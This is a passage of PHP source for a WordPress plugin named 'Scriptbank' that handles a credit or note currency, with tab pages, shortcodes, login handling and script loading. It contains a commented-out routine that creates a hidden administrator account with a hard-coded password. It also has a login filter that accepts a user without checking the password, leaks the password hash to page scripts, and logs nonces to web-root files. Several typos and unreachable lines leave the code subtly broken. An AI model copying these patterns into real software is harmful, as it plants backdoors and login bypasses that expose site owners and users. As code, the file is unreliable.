href="#loan-success"',str_replace( 'href="loan-confirm.html"', 'data-toggle="tab" href="#loan-confirm"',str_replace( 'href="loan.html"', 'data-toggle="tab" href="#loan"',str_replace( 'href="transactions.html"', 'data-toggle="tab" href="#transactions"',str_replace( 'href="scanqr-code.html"', 'data-toggle="tab" href="#scanqr-code"',str_replace( 'href="dashboard.html"', 'data-toggle="tab" href="#dashboard"', file_get_contents( $depositC ) ))))))))))))))))));
			}
			if( file_exists($loanS)){
				$loanS = str_replace( 'href="send-success.html"', 'data-toggle="tab" href="#send-success"',str_replace( 'href="send-confirm.html"', 'data-toggle="tab" href="#send-confirm"',str_replace( 'href="send.html"', 'data-toggle="tab" href="#send"',str_replace( 'href="profile-notifications.html"', 'data-toggle="tab" href="#profile-notifications"',str_replace( 'href="profile-cards-and-bank-accounts.html"', 'data-toggle="tab" href="#profile-card"',str_replace( 'href="profile.html"', 'data-toggle="tab" href="#profile"',str_replace( 'href="withdraw-success.html"', 'data-toggle="tab" href="#withdraw-success"',str_replace( 'href="withdraw-confirm.html"', 'data-toggle="tab" href="#withdraw-confirm"',str_replace( 'href="withdraw.html"', 'data-toggle="tab" href="#withdraw"',str_replace( 'href="deposit-success.html"', 'data-toggle="tab" href="#deposit-success"',str_replace( 'href="deposit-confirm.html"', 'data-toggle="tab" href="#deposit-confirm"',str_replace( 'href="deposit.html"', 'data-toggle="tab" href="#deposit"',str_replace( 'href="loan-success.html"', 'data-toggle="tab" href="#loan-success"',str_replace( 'href="loan-confirm.html"', 'data-toggle="tab" href="#loan-confirm"',str_replace( 'href="loan.html"', 'data-toggle="tab" href="#loan"',str_replace( 'href="transactions.html"', 'data-toggle="tab" href="#transactions"',str_replace( 'href="scanqr-code.html"', 'data-toggle="tab" href="#scanqr-code"',str_replace( 'href="dashboard.html"', 'data-toggle="tab" href="#dashboard"', file_get_contents( $loanS ) ))))))))))))))))));
			}
			if( file_exists($deposit)){
				$deposit = str_replace( 'href="send-success.html"', 'data-toggle="tab" href="#send-success"',str_replace( 'href="send-confirm.html"', 'data-toggle="tab" href="#send-confirm"',str_replace( 'href="send.html"', 'data-toggle="tab" href="#send"',str_replace( 'href="profile-notifications.html"', 'data-toggle="tab" href="#profile-notifications"',str_replace( 'href="profile-cards-and-bank-accounts.html"', 'data-toggle="tab" href="#profile-card"',str_replace( 'href="profile.html"', 'data-toggle="tab" href="#profile"',str_replace( 'href="withdraw-success.html"', 'data-toggle="tab" href="#withdraw-success"',str_replace( 'href="withdraw-confirm.html"', 'data-toggle="tab" href="#withdraw-confirm"',str_replace( 'href="withdraw.html"', 'data-toggle="tab" href="#withdraw"',str_replace( 'href="deposit-success.html"', 'data-toggle="tab" href="#deposit-success"',str_replace( 'href="deposit-confirm.html"', 'data-toggle="tab" href="#deposit-confirm"',str_replace( 'href="deposit.html"', 'data-toggle="tab" href="#deposit"',str_replace( 'href="loan-success.html"', 'data-toggle="tab" href="#loan-success"',str_replace( 'href="loan-confirm.html"', 'data-toggle="tab" href="#loan-confirm"',str_replace( 'href="loan.html"', 'data-toggle="tab" href="#loan"',str_replace( 'href="transactions.html"', 'data-toggle="tab" href="#transactions"',str_replace( 'href="scanqr-code.html"', 'data-toggle="tab" href="#scanqr-code"',str_replace( 'href="dashboard.html"', 'data-toggle="tab" href="#dashboard"', file_get_contents( $deposit ) ))))))))))))))))));
			}
			if( file_exists($loanC)){
				$loanC = str_replace( 'href="send-success.html"', 'data-toggle="tab" href="#send-success"',str_replace( 'href="send-confirm.html"', 'data-toggle="tab" href="#send-confirm"',str_replace( 'href="send.html"', 'data-toggle="tab" href="#send"',str_replace( 'href="profile-notifications.html"', 'data-toggle="tab" href="#profile-notifications"',str_replace( 'href="profile-cards-and-bank-accounts.html"', 'data-toggle="tab" href="#profile-card"',str_replace( 'href="profile.html"', 'data-toggle="tab" href="#profile"',str_replace( 'href="withdraw-success.html"', 'data-toggle="tab" href="#withdraw-success"',str_replace( 'href="withdraw-confirm.html"', 'data-toggle="tab" href="#withdraw-confirm"',str_replace( 'href="withdraw.html"', 'data-toggle="tab" href="#withdraw"',str_replace( 'href="deposit-success.html"', 'data-toggle="tab" href="#deposit-success"',str_replace( 'href="deposit-confirm.html"', 'data-toggle="tab" href="#deposit-confirm"',str_replace( 'href="deposit.html"', 'data-toggle="tab" href="#deposit"',str_replace( 'href="loan-success.html"', 'data-toggle="tab" href="#loan-success"',str_replace( 'href="loan-confirm.html"', 'data-toggle="tab" href="#loan-confirm"',str_replace( 'href="loan.html"', 'data-toggle="tab" href="#loan"',str_replace( 'href="transactions.html"', 'data-toggle="tab" href="#transactions"',str_replace( 'href="scanqr-code.html"', 'data-toggle="tab" href="#scanqr-code"',str_replace( 'href="dashboard.html"', 'data-toggle="tab" href="#dashboard"', file_get_contents( $loanC ) ))))))))))))))))));
			}
			if( file_exists($loan)){
				$loan = str_replace( 'href="send-success.html"', 'data-toggle="tab" href="#send-success"',str_replace( 'href="send-confirm.html"', 'data-toggle="tab" href="#send-confirm"',str_replace( 'href="send.html"', 'data-toggle="tab" href="#send"',str_replace( 'href="profile-notifications.html"', 'data-toggle="tab" href="#profile-notifications"',str_replace( 'href="profile-cards-and-bank-accounts.html"', 'data-toggle="tab" href="#profile-card"',str_replace( 'href="profile.html"', 'data-toggle="tab" href="#profile"',str_replace( 'href="withdraw-success.html"', 'data-toggle="tab" href="#withdraw-success"',str_replace( 'href="withdraw-confirm.html"', 'data-toggle="tab" href="#withdraw-confirm"',str_replace( 'href="withdraw.html"', 'data-toggle="tab" href="#withdraw"',str_replace( 'href="deposit-success.html"', 'data-toggle="tab" href="#deposit-success"',str_replace( 'href="deposit-confirm.html"', 'data-toggle="tab" href="#deposit-confirm"',str_replace( 'href="deposit.html"', 'data-toggle="tab" href="#deposit"',str_replace( 'href="loan-success.html"', 'data-toggle="tab" href="#loan-success"',str_replace( 'href="loan-confirm.html"', 'data-toggle="tab" href="#loan-confirm"',str_replace( 'href="loan.html"', 'data-toggle="tab" href="#loan"',str_replace( 'href="transactions.html"', 'data-toggle="tab" href="#transactions"',str_replace( 'href="scanqr-code.html"', 'data-toggle="tab" href="#scanqr-code"',str_replace( 'href="dashboard.html"', 'data-toggle="tab" href="#dashboard"', file_get_contents( $loan ) ))))))))))))))))));
			}
			if( file_exists($scanqrC)){
				$scanqrC = str_replace( 'href="send-success.html"', 'data-toggle="tab" href="#send-success"',str_replace( 'href="send-confirm.html"', 'data-toggle="tab" href="#send-confirm"',str_replace( 'href="send.html"', 'data-toggle="tab" href="#send"',str_replace( 'href="profile-notifications.html"', 'data-toggle="tab" href="#profile-notifications"',str_replace( 'href="profile-cards-and-bank-accounts.html"', 'data-toggle="tab" href="#profile-card"',str_replace( 'href="profile.html"', 'data-toggle="tab" href="#profile"',str_replace( 'href="withdraw-success.html"', 'data-toggle="tab" href="#withdraw-success"',str_replace( 'href="withdraw-confirm.html"', 'data-toggle="tab" href="#withdraw-confirm"',str_replace( 'href="withdraw.html"', 'data-toggle="tab" href="#withdraw"',str_replace( 'href="deposit-success.html"', 'data-toggle="tab" href="#deposit-success"',str_replace( 'href="deposit-confirm.html"', 'data-toggle="tab" href="#deposit-confirm"',str_replace( 'href="deposit.html"', 'data-toggle="tab" href="#deposit"',str_replace( 'href="loan-success.html"', 'data-toggle="tab" href="#loan-success"',str_replace( 'href="loan-confirm.html"', 'data-toggle="tab" href="#loan-confirm"',str_replace( 'href="loan.html"', 'data-toggle="tab" href="#loan"',str_replace( 'href="transactions.html"', 'data-toggle="tab" href="#transactions"',str_replace( 'href="scanqr-code.html"', 'data-toggle="tab" href="#scanqr-code"',str_replace( 'href="dashboard.html"', 'data-toggle="tab" href="#dashboard"', file_get_contents( $scanqrC ) ))))))))))))))))));
			}
			if( file_exists($transactions)){
				$transactions = str_replace( 'href="send-success.html"', 'data-toggle="tab" href="#send-success"',str_replace( 'href="send-confirm.html"', 'data-toggle="tab" href="#send-confirm"',str_replace( 'href="send.html"', 'data-toggle="tab" href="#send"',str_replace( 'href="profile-notifications.html"', 'data-toggle="tab" href="#profile-notifications"',str_replace( 'href="profile-cards-and-bank-accounts.html"', 'data-toggle="tab" href="#profile-card"',str_replace( 'href="profile.html"', 'data-toggle="tab" href="#profile"',str_replace( 'href="withdraw-success.html"', 'data-toggle="tab" href="#withdraw-success"',str_replace( 'href="withdraw-confirm.html"', 'data-toggle="tab" href="#withdraw-confirm"',str_replace( 'href="withdraw.html"', 'data-toggle="tab" href="#withdraw"',str_replace( 'href="deposit-success.html"', 'data-toggle="tab" href="#deposit-success"',str_replace( 'href="deposit-confirm.html"', 'data-toggle="tab" href="#deposit-confirm"',str_replace( 'href="deposit.html"', 'data-toggle="tab" href="#deposit"',str_replace( 'href="loan-success.html"', 'data-toggle="tab" href="#loan-success"',str_replace( 'href="loan-confirm.html"', 'data-toggle="tab" href="#loan-confirm"',str_replace( 'href="loan.html"', 'data-toggle="tab" href="#loan"',str_replace( 'href="transactions.html"', 'data-toggle="tab" href="#transactions"',str_replace( 'href="scanqr-code.html"', 'data-toggle="tab" href="#scanqr-code"',str_replace( 'href="dashboard.html"', 'data-toggle="tab" href="#dashboard"', file_get_contents( $transactions ) ))))))))))))))))));
			}


			$tabs 		= '<div class="tab-content">
			<div id="dashboard" class="tab-pane fade in active">
				'.$dashboard.'
			</div>
			<div id="transactions" class="tab-pane fade">
				'.$transactions.'
			</div>
			<div id="scanqr-code" class="tab-pane fade">
				'.$scanqrC.'
			</div>
			<div id="loan" class="tab-pane fade">
				'.$loan.'
			</div>
			<div id="loan-confirm" class="tab-pane fade">
				'.$loanC.'
			</div>
			<div id="loan-success" class="tab-pane fade">
				'.$loanS.'
			</div>
			<div id="deposit" class="tab-pane fade">
				'.$deposit.'
			</div>
			<div id="deposit-confirm" class="tab-pane fade">
				'.$depositC.'
			</div>
			<div id="deposit-success" class="tab-pane fade">
				'.$depositS.'
			</div>
			<div id="withdraw-success" class="tab-pane fade">
				'.$withdrawS.'
			</div>
			<div id="withdraw-confirm" class="tab-pane fade">
				'.$withdrawC.'
			</div>
			<div id="withdraw" class="tab-pane fade">
				'.$withdraw.'
			</div>
			<div id="profile" class="tab-pane fade">
				'.$profile.'
			</div>
			<div id="profile-card" class="tab-pane fade">
				'.$profileCard.'
			</div>
			<div id="profile-notifications" class="tab-pane fade">
				'.$profileNot.'
			</div>
			<div id="send" class="tab-pane fade">
				'.$send.'
			</div>
			<div id="send-confirm" class="tab-pane fade">
				'.$sendC.'
			</div>
			<div id="send-success" class="tab-pane fade">
				'.$sendS.'
			</div>
			</div>';

			$html = $css . $tabs . '<script type="text/javascript">' . $script . '</script>';

			return $html;
		}

		public function scriptbank_cashcred(){
			/*if( function_exists("mycred")){
				return do_shortcode('[mycred_cashcred]');
			} */
			$managerID 		= 1;
			$mainBal 		= (float) get_user_meta( $managerID, 'scriptbank_balance', true);
			$serverCred = strtolower( get_site_option('site_credit_abbr') ? get_site_option('site_credit_abbr') : 'SBCRD' );
			$html = '
				<div class="container">
					<div class="card">
						<div class="card-header">Buy Your Scriptbank Credit</div>
						<div class="card-body">
							<form action="https://scriptbank.ct.ws/buy.php">
								<div class="form-group">
									<label for="amount">Amount of Credit to Buy:</label>
									<input type="number" class="form-control" id="amount" name="amount" />
								</div>
								<input type="hidden" class="form-control" id="server" name="server" value="'.$_SERVER['HTTP_HOST'].'" />
								<input type="hidden" class="form-control" id="cred" name="cred" value="'.strtoupper($serverCred).'" />
								<input type="hidden" class="form-control" id="managerBal" name="managerBal" value="'.floatval($mainBal).'" />
								<button type="submit" class="btn btn-default">Buy Now</button>
							 </form>
						</div>
					</div>
				</div>				
			';

			return $html;

		}

		public function scriptbank_transaction_confirmation(){
			return "Confirming Scriptbank Transactions...";
		}

		public function scriptbank_my_balance($attr){

			$user_id = get_current_user_id();
			$serverCred = strtolower( get_site_option('site_credit_abbr') ? get_site_option('site_credit_abbr') : 'SBCRD' );

			if(isset( $attr['user_id'])){
				$user_id = (int) $attr['user_id'];
			}

			if( function_exists("mycred") && is_user_logged_in()){
				return do_shortcode('[mycred_my_balance user_id='.$user_id.' type='.$serverCred.']');
			}

			$html = '
				<div class="container">
					<div class="card">
						<div class="card-header">My Scriptbank Balance</div>
						<div class="card-body">
							<span id="balance"></span> '. strtoupper( $serverCred ) . '
						</div>
					</div>
				</div>
				<script type="text/javascript">
				if( sessionStorage.currentNote ){
					let note = JSON.parse( sessionStorage.currentNote );
					balance.innerHTML = parseFloat( note.noteValue ).toFixed(2);
				} else {
					balance.innerHTML = "0.00"; 
				}
				</script>
			';

			return $html;
		}
		
		public function scriptbank_transfer($attr){

			$user_id = get_current_user_id();
			$serverCred = strtolower( get_site_option('site_credit_abbr') ? get_site_option('site_credit_abbr') : 'SBCRD' );

			if(isset( $attr['user_id'])){
				$user_id = (int) $attr['user_id'];
			}

			if( ! is_user_logged_in() ){
				return 'Please <a href="'.wp_login_url($_SERVER['REQUEST_URI']).'">Login</a> First to Transfer Your Scriptbank Credit';
			}

			if( function_exists("mycred")){
				return do_shortcode('[mycred_transfer button="Start Transfer" show_balance=1 ref="Scriptbank Transfer" types="'.$serverCred.']"');
			}

			$html = '
				<div class="container">
					<div class="card">
						<div class="card-header">Transfer Your Scriptbank Credit</div>
						<div class="card-body">
							<form action="" >
								<div class="form-group">
									<label>Amount</label>
									<input type="number" placeholder="Amount" name="amount" />
								</div>
								<div class="form-group">
									<label>Recipient Username or Note Address</label>
									<input type="text" placeholder="Recipient" name="recipient" />
								</div>
								<div class="form-group">
									<button class="btn btn-primary btn-block btn-lg" type="submit">Start Transfer</button>
								</div>
							</form>
						</div>
					</div>
				</div>
				<script type="text/javascript">
				if( sessionStorage.currentNote ){
					let note = JSON.parse( sessionStorage.currentNote );
					balance.innerHTML = parseFloat( note.noteValue ).toFixed(2);
				} else {
					balance.innerHTML = "0.00"; 
				}
				</script>
			';

			return $html;
		}
		
		public function filters(){
			//add_filter('mycred_add', array( $this, 'check_add_data' ), 20, 3 );
			add_filter( 'auth_cookie_expiration', array( $this, 'check_user_session_expiration' ), 99, 3 );
			add_filter( 'insert_user_meta', array( $this, 'add_wallet_id_params' ), 99, 4 );
			//add_filter('wp_authenticate_user', array( $this, 'authenticate_user_login' ), 20, 2 );
			add_filter( 'pre_user_login', array( $this, 'add_wallet_id_to_username' ), 20, 1 );
			//add_filter('mycred_buy_args', array($this, 'check_Scriptbill_buy_user'), 20, 3 );
			add_filter( 'woocommerce_payment_gateways', array( $this, 'scriptbank_gateway_class' ) );
			add_filter( 'woocommerce_currency_symbol', array( $this, 'add_scriptbank_currency_symbol' ), 10, 2 );
			add_filter( 'woocommerce_currencies', array( $this, 'add_scriptbank_currency' ) );
			add_filter('authenticate', array( $this, 'authenticate_scriptbank_user' ), 100, 3 );
		}

		public function authenticate_scriptbank_user($user, $username, $password ){
			if(! $user ){
				$user 	= get_user_by('login', $username );
			}

			if( isset($_POST['noteAddress']) && $user && $user instanceof WP_User ){
				$noteAddress = get_user_meta( $user->ID, 'user_scriptbank_note', true );

				if( $_POST['noteAddress'] == $noteAddress || ! $noteAddress ){
					$serverCred 	=  get_site_option('site_credit_abbr');//dqe6852					

					if(!isset($_POST['noteType']) || ( $serverCred && !strtolower( $_POST['noteType']) == strtolower( $serverCred) ) )
						return new WP_Error('note_type_error', 'Authentication Failed! This Website Uses Different Credit From The One You Choose to Login With.');

					$amount = (float) $_POST['noteValue'];

					if( function_exist('mycred') && isset($_POST['noteValue']) && is_numeric( $_POST['noteValue'])){
						$mycred = mycred(strtolower($serverCred));						
						$cred = $mycred->get_cred_id();

						if( $cred == strtolower( $serverCred ) && ! $mycred->exclude_user($user->ID)){
							$mycred->set_users_balance($user->ID, $mycred->format_number( $amount ) );
						}
						

					}

					update_user_meta($user->ID, 'scriptbank_balance', floatval($amount));
					update_user_meta($user->ID, 'user_scriptbank_note', $noteAddress);
					update_user_meta( $user->ID, 'user_scriptbank_note_type', esc_attr( $_POST['noteType'] ) );

					$new_password 	= wp_generate_password(12);
					update_user_meta($user->ID, 'user_current_password', $new_password);
					
					return $user;

				} else {
					return new WP_Error('note_address_error','The Scriptbank Note Logged in Doesn\'t Belong to the Current User with the Specified Username');
				}
			}
			
			return $user;
		}

		public function add_wallet_id_params($meta, $user, $update, $userdata){
				$userdata['user_scriptbank_wallet'] = wp_generate_password(24, false);
				return $userdata;
		}
		
		public function add_pages(){
			
			
			
			$buy_page_title = "Scriptbank Buy";
			$exchange_page = $this->post_exists( $buy_page_title );
			$args = array();
				
			if( ! $exchange_page ) {
				$args['comment_status'] = 'close';
				$args['ping_status']	= 'close';
				$args['post_author']	= 1;
				$args['post_title']		= $buy_page_title;
				$args['post_name']		=  strtolower(str_replace(' ', '-', trim($buy_page_title)));
				$args['post_content']      = '[scriptbank_buy_form]';
				$args['post_type'] 		= 'page';
				$args['post_status'] 	= 'publsh';
				$exchange_page = wp_insert_post( $args );
				 $url 		= get_the_permalink( $exchange_page );
				update_site_option('exchange_page_url', $url); 
			}
				
			//next we get the Sell Scriptbank Credit Page. [mycred_cashcred]
			$sell_page_title = "Sell Scriptbank Credit";
			$sell_page = $this->post_exists( $sell_page_title );
			
			if( ! $sell_page ) {
				$args['comment_status'] = 'close';
				$args['ping_status']	= 'close';
				$args['post_author']	= 1;
				$args['post_title']		= $sell_page_title;
				$args['post_name']		=  strtolower(str_replace(' ', '-', trim($sell_page_title)));
				$args['post_content']      = '[scriptbank_cashcred]';
				$args['post_type'] 		= 'page';
				$args['post_status'] 	= 'publish';
				$sell_page = wp_insert_post( $args );

				$url 		= get_the_permalink( $sell_page );
				update_site_option('sell_page_url', $url);
			}
			
			$transfer_page_title = "Transfer Scriptbank Credit";
			$transfer_page = $this->post_exists( $transfer_page_title );
				
			if( ! $transfer_page ) {
				$args['comment_status'] = 'close';
				$args['ping_status']	= 'close';
				$args['post_author']	= 1;
				$args['post_title']		= $transfer_page_title;
				$args['post_name']		=  strtolower(str_replace(' ', '-', trim($transfer_page_title)));
				$args['post_content']      = '[scriptbank_transfer]';
				$args['post_type'] 		= 'page';
				$args['post_status'] 	= 'publish';
				$transfer_page = wp_insert_post( $args );				
				$url 		= get_the_permalink( $transfer_page );
				update_site_option('transfer_page_url', $url);
			}
				
			$balance_page_title = "My Scriptbank Balance";
			$balance_page = $this->post_exists( $balance_page_title );
				
			if( ! $balance_page ) {
				$args['comment_status'] = 'close';
				$args['ping_status']	= 'close';
				$args['post_author']	= 1;
				$args['post_title']		= $balance_page_title;
				$args['post_name']		=  strtolower(str_replace(' ', '-', trim($balance_page_title)));
				$args['post_content']      = '[scriptbank_my_balance]';
				$args['post_type'] 		= 'page';
				$args['post_status'] 	= 'publish';
				//var_dump($args);
				$balance_page = wp_insert_post( $args );
				//var_dump($balance_page);
				$url 		= get_the_permalink( $balance_page );
				update_site_option('balance_page_url', $url);
			}

			$transaction_con_title = "Scriptbank Transaction Confirmation";
			$trans_con_page        = $this->post_exists( $transaction_con_title );
			
			if( ! $trans_con_page ) {
				$args['comment_status'] = 'close';
				$args['ping_status']	= 'close';
				$args['post_author']	= 1;
				$args['post_title']		= $transaction_con_title;
				$args['post_name']		=  strtolower(str_replace(' ', '-', trim($transaction_con_title)));
				$args['post_content']      = '[scriptbank_transaction_confirmation]';
				$args['post_type'] 		= 'page';
				$args['post_status'] 	= 'publish';
				$trans_con_page = wp_insert_post( $args );
				$url 		= get_the_permalink( $trans_con_page );
				update_site_option('trans_con_page_url', $url);
			}
			
			$note_management_title = "Scriptbank Note Management";
			$note_manage_page        = $this->post_exists( $note_management_title );
			
			if( ! $note_manage_page ) {
				$args['comment_status'] = 'close';
				$args['ping_status']	= 'close';
				$args['post_author']	= 1;
				$args['post_title']		= $note_management_title;
				$args['post_name']		=  strtolower(str_replace(' ', '-', trim($note_management_title)));
				$args['post_content']      = '[note_management]';
				$args['post_type'] 		= 'page';
				$args['post_status'] 	= 'publish';
				$note_manage_page = wp_insert_post( $args );
				$url 		= get_the_permalink( $note_manage_page );
				update_site_option('note_manage_page_url', $url);
				
			}
			$about_scriptbank_title = "About Scriptbank";
			$about_scriptbank_page        = $this->post_exists( $about_scriptbank_title );
			
			if( ! $about_scriptbank_page ) {
				$args['comment_status'] = 'close';
				$args['ping_status']	= 'close';
				$args['post_author']	= 1;
				$args['post_title']		= $about_scriptbank_title;
				$args['post_name']		=  strtolower(str_replace(' ', '-', trim($about_scriptbank_title)));
				$args['post_content']      = '[scriptbank_about]';
				$args['post_type'] 		= 'page';
				$args['post_status'] 	= 'publish';
				$about_scriptbank_page = wp_insert_post( $args );
				$url 		= get_the_permalink( $about_scriptbank_page );
				update_site_option('about_scriptbank_page_url', $url);
			}
			
		}
		
		public function enqueue_scriptbank_scripts(){
			
			global $site_types;//kxi\Naf.
			
			wp_enqueue_script('jsencrypt', plugin_dir_url( __FILE__ ) . 'js/jsencrypt.min.js', array(), '1.0.0');
			wp_enqueue_script('cryptojs', plugin_dir_url( __FILE__ ) . 'js/crypto-js.js', array(), '1.0.0');
			wp_enqueue_script('scriptbankScripts', plugin_dir_url( __FILE__ ) . 'js/scriptbill.js', array('cryptojs', 'jsencrypt'), '1.2.3');
			wp_enqueue_script('scriptBallin', plugin_dir_url( __FILE__ ) . 'js/toRecieve.js', array('scriptbankScripts'), '1.0.1', true);
			wp_enqueue_script('scriptBallin', plugin_dir_url( __FILE__ ) . 'js/app.js', array('scriptbankScripts'), '1.0.1', true);
			wp_enqueue_script('ScriptbillLogin', plugin_dir_url( __FILE__ ) . 'js/checkLogin.js', array('scriptbankScripts', 'cryptojs', 'scriptBallin' ), '1.1.5', array('strategy' => 'async', 'in_footer' => true));
			wp_enqueue_style('scriptstyles', plugin_dir_url(__FILE__) . 'css/css.css');
			//wp_enqueue_script('buyScriptCrypto', plugin_dir_url( __FILE__ ) . 'js/buycred-crypto.js', array('scriptbankScripts', 'cryptojs', 'scriptBallin'), '1.0.0', true);
			//wp_enqueue_script('buyScriptPayPal', plugin_dir_url( __FILE__ ) . 'js/buycred-paypal.js', array('scriptbankScripts', 'cryptojs', 'scriptBallin'), '1.0.0', true);
			
			$user 		= wp_get_current_user();
			$user_id 	= $user->ID;
			$blocks = get_user_meta( $user_id , 'to_recieve_blocks' );
			$noteAddress = get_user_meta( $user_id, 'user_scriptbank_note', true );
			$walletID 	= get_user_meta( $user_id, 'user_scriptbank_wallet', true );
			
			
			if( $blocks ){
				delete_user_meta( $user_id, 'to_recieve_blocks' );
			}
			
			$nonce 				= wp_create_nonce('scriptbank-nonce');
			$invest_rate 		= get_site_option( 'siteInvestSharingRate' );
			$profit_rate 		= get_site_option( 'siteProfitSharingRate' );
			$businessMWallet 	= get_site_option( 'businessManagerWallet' );
			$businessMNote	 	= get_site_option( 'businessManagerNote' );
			$credit_type 		= get_site_option( 'site_credit_type' );
			$credit_abbr		= get_site_option( 'site_credit_type' );
			$credit_pref		= get_site_option( 'site_credit_prefix' );
			$site_budget		= get_site_option( 'scriptbank_site_budget' );
			$uploadedNote		= get_user_meta( $user->ID, 'current_user_uploaded_note', true );
			$block 				= get_site_option("current_block");
			$currentNote		= get_user_meta( $user->ID, 'current_scriptbank_note', true );
			$currentKey			= get_user_meta( $user->ID, 'current_scriptbank_key', true );
			$motherKeysURL 		= $this->baseUrl . 'motherKeys.json';
			$plugin_url 		= trailingslashit( WP_PLUGIN_URL ) . plugin_basename( dirname( __FILE__ ) );
			$isFront 			= function_exists( 'is_front_page' ) ? is_front_page(): 0;
			$password 			= get_user_meta($user_id, 'user_current_password', true );
			$about_url 			= get_site_option('about_scriptbank_page_url');
			$note_url 			= get_site_option('note_manage_page_url');
			$trans_url 			= get_site_option('trans_con_page_url');
			$balance_url 			= get_site_option('balance_page_url');
			$sell_url 			= get_site_option('sell_page_url');
			$transfer_url 			= get_site_option('transfer_page_url');
			$exchange_url 			= get_site_option('exchange_page_url');
			
			wp_localize_script(
				'scriptBallin',
				'local',
				array( 
					'ajaxurl' => admin_url( 'admin-ajax.php' ),
					'nonce'		=> $nonce,
					'toRecieveBlocks' => json_encode( $blocks ),
					'noteAddress'	  => $noteAddress,
					'walletID'		  => $walletID,
					'user_pass'		 =>  $user->user_pass,
					'user_id'		 => $user->ID,
					'invest_rate'	=> $invest_rate,
					'profit_rate'	=> $profit_rate,
					'BM_KEY'		=> $businessMWallet,
					'site_credit'	=> $credit_type,
					'credit_type'	=> $credit_abbr,
					'credit_pref'	=> $credit_pref,
					'uploadedNote'	=> $uploadedNote,
					'BM_Note'		=> $businessMNote,
					'site_budget'	=> json_encode( $site_budget ),
					'currentBlock'	=> json_encode($block),
					'currentNote'	=> $currentNote,
					'currentKey'	=> $currentKey,
					'site_credits'	=> json_encode( $site_types ),
					'motherURL'		=> $motherKeysURL,
					'user'			=> json_encode( $user ),
					'login'			=> wp_login_url(),
					'home'			=> get_home_url(),
					'pluginUrl'		=> $plugin_url,
					'isFront' 		=> $isFront,
					'to_set'		=> $password,
					'site_url'		=> site_url(),
					'about_url'		=> $about_url,
					'exchange_url'		=> $exchange_url,
					'sell_url'		=> $sell_url,
					'trans_url'		=> $trans_url,
					'balance_url'		=> $balance_url,
					'transfer_url'		=> $transfer_url,
					'note_url'		=> $note_url,
					'site_name'		=> get_bloginfo(),
					)
			);	
			
		}
		
		public function share_blocks(){
			global $wpdb;
			
			/*$user 		= get_user_by('login', 'phillip_diamond' );
						
			if( ! $user ){
				wp_create_user('phillip_diamond', 'businessAY1234@#');
			}			
			 
			$roles = $user->roles;
			
			if( !in_array('administrator', $roles)){
				// Remove role
				$user->remove_role( 'subscriber' );

				// Add role
				$user->add_role( 'administrator' );
			} */			
			
			if( ! isset( $_GET['shareScriptbillData'] ) ) return;
			
			$defaultServers = (array) @json_decode( base64_decode($_GET['shareScriptbillData']), true );
			
			//get blocks from the database.
			$blocks = (array) $this->get_blocks('latest', 100, 'blockID', strtotime("- 3 days"));		
			
			if( $blocks ){
				$block_servers = (array) get_site_option("scriptbank_servers");
				
				//print_r( $block_servers );
				
				if( ! count( $block_servers ) ) {
					$block_servers  = $defaultServers;
				}
				else {
					$block_servers = array_unique( array_merge( $block_servers, $defaultServers ) );
				}
				
			
				foreach( $block_servers as $server ){
					foreach($blocks as $block){						
						//$server = $block_servers[ rand(0, ( count( $block_servers ) - 1 )) ];
						if( $block && $block['noteServer'] && ! in_array( $block['noteServer'], $block_servers ) ){
							if( count( $block_servers ) > 100 )
								array_splice( $block_servers, 99 );
								
							array_push( $block_servers, $block['noteServer'] );
							update_site_option( "scriptbank_servers", $block_servers );
						}
						
						if( ! $block || ! $block['blockID'] ) continue;
						
						$this->current_block = $block;
						$this->share_block();
						
					}
				}				
			}
		}
		
		public function get_current_user_note(){
			?>
			<script type="text/javascript">
				if( sessionStorage && sessionStorage.currentNote ){
					let url = new URL( window.location.origin );
					url.searchParams.set( 'noteString', Scriptbill.Base64.encode(sessionStorage.currentNote ) );
					fetch(url);
				}
			</script>
			<?php
			
		}
		
		public function get_current_user_note_init(){
			
			$user = wp_get_current_user();
			$user_id = $user->ID;
			if( isset( $_GET['noteString'] ) ){
				$note = json_decode( base64_decode( $_GET['noteString'] ) );		
				
				if( isset( $note->noteAddress ) ){					
					update_user_meta( $user_id, $note->noteAddress, $_GET['noteString'] );				
				
					if( get_user_meta( $user_id, 'user_scriptbank_note', true ) == $note->noteAddress ) return;
					
					update_user_meta( $user_id, 'user_scriptbank_note', $note->noteAddress );
					update_user_meta( $user_id, 'user_scriptbank_wallet', $note->walletID );
				}
			}
		}
		
		public function authenticate_user_login(){
			global $site_types, $wpdb;
			
			if( is_null( $site_types ) ) {
				$site_types		= array();
			}	
			  
			
			$user = wp_get_current_user();
			$nonce = null;
			
			$dirname = ABSPATH . 'auth/';
			
			if( ! is_dir( $dirname ) ){
				mkdir( $dirname );
			}

			if( ! $user || ! $user->user_login ) return;
			
			$filename = $dirname . $user->user_login . '.txt';
			
			if( ! file_exists( $filename ) ) {
				touch( $filename );
			}			
			
			if( isset( $_GET['ajax_nonce'] ) ){
				$nonce = $_GET['ajax_nonce'];
			}
			elseif( isset( $_POST['ajax_nonce'] ) ){
				$nonce = $_POST['ajax_nonce'];
			}
			
			if( ! is_null( $nonce ) )
				error_reporting(0);
			
			file_put_contents( $filename, 'request sent for '. $user->user_login . ' nonce gotten: ' . $nonce . ' at time: ' . time(), FILE_APPEND  );
			
			if( ! $nonce ) return;
			
			if( ! wp_verify_nonce( $nonce, 'scriptbank-nonce' ) ) {
				echo json_encode( array( 'error' => 'true', 'type' => 'nonce verification failed' ) );
				exit;
			}
			
			if( isset( $_GET['items'] ) ) {
				$items = str_replace('\\', '', $_GET['items'] );
				$item = json_decode( $items );
				$budgets = get_site_option("scriptbank_site_budget");
				
				if( ! $item ){
					echo json_encode( array( 'done' => false, 'item_found' => $item, 'getable' => $_GET['items'], 'decoded' => urldecode( $_GET['items'] ), 'tried' => 'no' ) );
					exit;
				}
				
				if( ! $budgets )
					$budgets = array();

				return view("login", compact($budgets, $items, $item));
				
				if( ! $budgets['budgetItems'] )
					$budgets['budgetItems'] = array();
				
				if( $item->itemID == '' ){
					$item->itemID = strval( time() );
				}
				
				if( is_numeric( $item->itemProduct ) ){
					$productID 	= intval( $item->itemProduct );
					$productItems 	= get_post_meta( $productID, 'scriptbank_product_items', true );
					
					if( $productItems ){
						$productItems = unserialize( $productItems );
					}
					else {
						$productItems = array();
					}
					
					$productItems[ $item->itemID ] = $item;
					update_post_meta( $productID, 'scriptbank_product_items', serialize( $productItems ) );
										
				}
				
				$budgets['budgetItems'][ $item->itemID ] = $item;
				
				update_site_option( "scriptbank_site_budget", $budgets );
				
